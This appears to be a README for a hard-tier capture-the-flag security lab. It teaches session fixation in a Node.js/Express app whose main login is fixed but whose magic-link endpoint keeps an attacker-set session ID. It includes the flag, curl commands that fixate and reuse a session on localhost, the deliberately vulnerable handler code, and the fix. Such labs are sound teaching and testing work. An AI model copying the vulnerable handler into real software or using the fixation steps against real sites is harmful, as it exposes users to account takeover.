# Session Fixation — Hard

**Category:** 01-auth (Login/Signup)
**Stack:** Node.js / Express
**Difficulty:** Hard — main login genuinely fixed; bug hides in a secondary auth flow

## Real-World Context

Session fixation is well-understood on standard login forms now — most mature apps get that flow right. Where it still hides is in newer, less-scrutinized auth paths added later: magic links, "login with device," SSO callback handlers. This lab's structure (fixed primary login, vulnerable secondary flow) mirrors that real-world pattern directly, consistent with how the hard tiers in this category's earlier labs also moved the bug to a less obvious endpoint.

## Objective

The standard login form is properly fixed — confirm that first. This app also has a magic-link (passwordless) login. Find it and prove it reintroduces the bug.

Flag: `FLAG{session_fixation_hard_ok}`

## How to Run

```bash
chmod +x run.sh
./run.sh   # port 8303
```
Visit: `http://localhost:8303/login`

A demo magic-link token is pre-seeded for testing: `demo-magic-token-abc123`

## Tools to Use

- **Burp Suite** — check `Set-Cookie` behavior across both flows (`/victim-logs-in` vs. the magic-link endpoint) and compare.
- **curl** — same fixation methodology as the earlier tiers, just pointed at a different endpoint.

## Hints

1. Confirm the standard login is really fixed: fix a session, trigger `/victim-logs-in`, then try the old ID on `/dashboard`. It should fail now.
2. This app has a passwordless "magic link" feature. What request does clicking that link actually make, and does it touch the session cookie at all?
3. Try the same fixation methodology — set your own `sessionId` first — but this time hit the magic-link URL instead of the normal login form.

## Curl Hints

```bash
# Confirm the FIX works on the main flow:
curl -s -b "sessionId=my-fixed-id-789" http://localhost:8303/login -o /dev/null
curl -s -b "sessionId=my-fixed-id-789" -X POST http://localhost:8303/victim-logs-in
curl -s -b "sessionId=my-fixed-id-789" http://localhost:8303/dashboard   # should now fail

# Now try the magic-link flow with a fixed session:
curl -s -b "sessionId=attacker-magic-fixed-999" "http://localhost:8303/magic-login?token=demo-magic-token-abc123"
curl -s -b "sessionId=attacker-magic-fixed-999" http://localhost:8303/dashboard
```

## What's Actually Happening

```js
app.get('/magic-login', (req, res) => {
  const username = magicTokens[req.query.token];
  const sid = ensureSession(req, res); // 🚨 keeps whatever ID was already there
  sessions[sid].user = username;
  ...
});
```
The magic-link handler was clearly written separately from the main login flow — it authenticates whichever session is already active, with no regeneration step at all. It's the exact same bug class as the easy tier, just relocated to a feature that likely wasn't in scope the last time someone reviewed session handling. Real fix: every authentication entry point — not just the "main" one — needs to regenerate the session ID on success. This is a good candidate for a shared `completeLogin(req, res, username)` helper that all auth flows call, so the fix only has to live in one place.
